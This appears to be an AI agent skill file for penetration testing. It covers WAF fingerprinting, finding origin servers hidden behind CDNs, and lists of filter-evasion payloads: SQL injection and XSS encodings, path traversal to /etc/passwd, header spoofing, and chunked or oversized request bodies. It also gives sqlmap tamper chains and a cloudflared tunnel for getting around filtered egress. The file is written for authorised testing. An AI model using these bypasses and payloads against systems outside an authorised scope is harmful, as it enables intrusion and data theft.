---
name: waf-bypass
description: "Invoke skill when a WAF, CDN, or reverse proxy blocks or filters the payloads the engagement needs: fingerprint the device, find the real origin behind the CDN, then defeat the filter with encoding, case, comment, whitespace, parameter pollution, content-type and method mutation, chunked/oversized bodies, and header spoofing — and prove the bypass by getting the payload to the backend."
---

# WAF bypass

A WAF finding is only real when the same payload that got a 403 now reaches the application and behaves. "WAF detected" alone is a note, not a finding.

## Boundaries

- Fingerprint first, mutate second. Blind payload spraying against an unknown device wastes the request budget and trips the block counter.
- Stay inside the engagement's rate budget. WAFs ban by IP; a ban mid-engagement costs more than a slow run.
- Origin discovery is read-only. Do not touch the origin's admin surface unless the scope names it.
- Record the exact request that bypassed — full headers, encoding, and the response — or the finding is unreproducible.

## Phase 1: fingerprint the device

```bash
wafw00f -a https://target.tld          # device + vendor, all signatures
curl -sI https://target.tld | head -30 # server, cf-ray, x-sucuri, x-akamai
```

Read the block page itself: vendor string, ray ID, error code, cookie name. A 403 with `cf-ray` is Cloudflare; `x-sucuri-id` is Sucuri; `Reference #18.` is Akamai. Note the exact rule that fired — SQL keyword, XSS tag, path traversal, or a generic anomaly score.

## Phase 2: find the origin behind the CDN

The WAF is only in front. Reach the backend directly and the filter is gone.

```bash
# historical DNS, cert SANs, subdomains that skip the CDN
curl -s "https://crt.sh/?q=%25.target.tld&output=json" | jq -r '.[].name_value' | sort -u
# direct-connect candidates: mail, vpn, dev, staging, cpanel, ftp, direct, origin
for h in direct origin dev staging mail ftp cpanel; do getent hosts $h.target.tld; done
# confirm the origin: same app, no WAF headers
curl -sI --resolve target.tld:443:ORIGIN_IP https://target.tld
```

Also try the bare IP with `Host:` set, alternate ports (8080, 8443, 2082, 2083, 2095), and IPv6. A `--resolve` hit that returns the app without `cf-ray` is the origin.

## Phase 3: encoding and syntax mutation

Only after the fingerprint names the rule class. Each line is one hypothesis; keep the ones that return 200 with the payload reflected or executed.

- **Case**: `SeLeCt`, `<ScRiPt>`, `../` → `..\`
- **Comments**: `/*!50000SELECT*/`, `SE/**/LECT`, `<!--#-->`, `#` in MySQL, `--` variants
- **Whitespace**: `%09`, `%0a`, `%0b`, `%0c`, `%0d`, `%a0`, `+`, `/**/`
- **URL encoding**: single `%27`, double `%2527`, mixed `%U0027`, overlong UTF-8 `%c0%a7`
- **Unicode / HTML entities**: `&#x27;`, `'`, `\u0027`
- **Keyword split**: `SEL/**/ECT`, `UN/**/ION`, `CONCAT(0x41,0x42)`
- **Alternate syntax**: `||` for `OR`, `&&` for `AND`, `<>` for `!=`, `LIKE` for `=`, `BETWEEN`, `IN`
- **Function swap**: `SUBSTR`→`MID`/`RIGHT`, `ASCII`→`ORD`, `SLEEP`→`BENCHMARK`/`pg_sleep`
- **Path**: `..%2f`, `....//`, `%2e%2e/`, `..;/`, `.%2e/`, absolute `/etc/passwd`, `....\/`
- **XSS**: `<svg/onload=`, `<img src=x onerror=`, `<details open ontoggle=`, `javascript:` with tab/newline, `srcdoc`

## Phase 4: transport-level evasion

The filter parses the request; change what it parses.

- **Content-Type swap**: send a JSON body as `application/x-www-form-urlencoded`, `text/plain`, `multipart/form-data`, or `application/xml` — many rules only inspect one parser.
- **Method swap**: `POST` where `GET` is filtered, `PUT`, `PATCH`, `OPTIONS`, and `HEAD` for reflection checks.
- **Parameter pollution**: duplicate the parameter (`id=1&id=PAYLOAD`), array form (`id[]=`), and reorder so the backend takes the second value.
- **Chunked body**: `Transfer-Encoding: chunked` splits the payload across chunks the WAF reassembles differently.
- **Oversized body**: pad past the inspection limit (commonly 128 KB) so the tail is uninspected.
- **Header spoofing**: `X-Forwarded-For`, `X-Real-IP`, `X-Originating-IP`, `X-Client-IP`, `X-Forwarded-Host`, `X-Original-URL`, `X-Rewrite-URL` — the last two reach the backend path directly on some stacks.
- **HTTP/1.0 and no `Host`**: some rules only run on HTTP/1.1.
- **Path confusion**: `/api/../admin`, `/api/%2e%2e/admin`, `/.;/admin`, trailing `%00`, double slash.

## Phase 5: prove it and hand off

Replay the winning request three times. Then run the real attack through the bypass: `sqlmap --tamper=...` with the working encoding, `ffuf` with the working header set, `x8` for hidden parameters, `nomore403` for the 403/401 path set. Capture the request, the response, and the backend behaviour (row returned, alert fired, file read).

## Tools

| Tool | Use | Notes |
|---|---|---|
| wafw00f | fingerprint the device | already in the worker image |
| nomore403 | 403/401 bypass path and header set | `-u URL`, `--jsonl -o out.jsonl` |
| byp4xx | verb, header, UA, extension, path mutation | `--rate N` to stay under the ban threshold |
| x8 | hidden parameter discovery behind the filter | amd64 only; `-w wordlist` |
| crlfuzz | CRLF injection through the proxy | `-u URL`, `-c` concurrency |
| cloudflared | tunnel out when egress is filtered | `cloudflared tunnel --url http://localhost:PORT` |
| ffuf | replay the winning mutation at scale | `-H` the bypass header, `-rate` |
| sqlmap | `--tamper` chain once the encoding is known | `--tamper=space2comment,between,randomcase` |
| curl | every single hypothesis | always available |

## Completion self-check

- [ ] device fingerprinted, vendor and rule class named.
- [ ] origin-behind-CDN attempted before payload mutation.
- [ ] the bypass request captured in full and replayed three times.
- [ ] the real attack run through the bypass, backend behaviour shown.
- [ ] the blocked payload and the bypassing payload both in the evidence.

---
## Worker checklist (every run)

- Restate the intent in one line and do only that; no opportunistic detours.
- Fingerprint before mutating; write the `wafw00f` output into the task directory first.
- One mutation per request; log the exact request line, headers, and status for each.
- Record each candidate as a fact with its evidence: payload, encoding, status, response body.
- Stop on the first environmental failure (missing tool, blocked egress, TLS/proxy) and hand off with one copy-pastable command.
- Respect pacing: 2 req/s per host unless the WAF's ban threshold is known to be higher.
- Before finishing: list what was tested, what was skipped, and why.
- Never claim a bypass you did not observe; quote the raw status line and body.

## Penetration testing checklist

- [ ] `wafw00f -a` run, vendor and rule class recorded.
- [ ] origin discovery: crt.sh SANs, direct/dev/staging/mail hosts, bare IP with `Host:`, alternate ports.
- [ ] case, comment, whitespace, and encoding mutations against the named rule class.
- [ ] content-type, method, and parameter-pollution swaps.
- [ ] chunked and oversized-body tests.
- [ ] `X-Forwarded-For` / `X-Original-URL` / `X-Rewrite-URL` header spoofing.
- [ ] path confusion variants.
- [ ] winning request replayed three times, backend behaviour shown.
- [ ] real attack (sqlmap tamper, ffuf, x8) run through the bypass.
- [ ] negative results recorded: "blocked by rule X" with the tested payload is coverage.
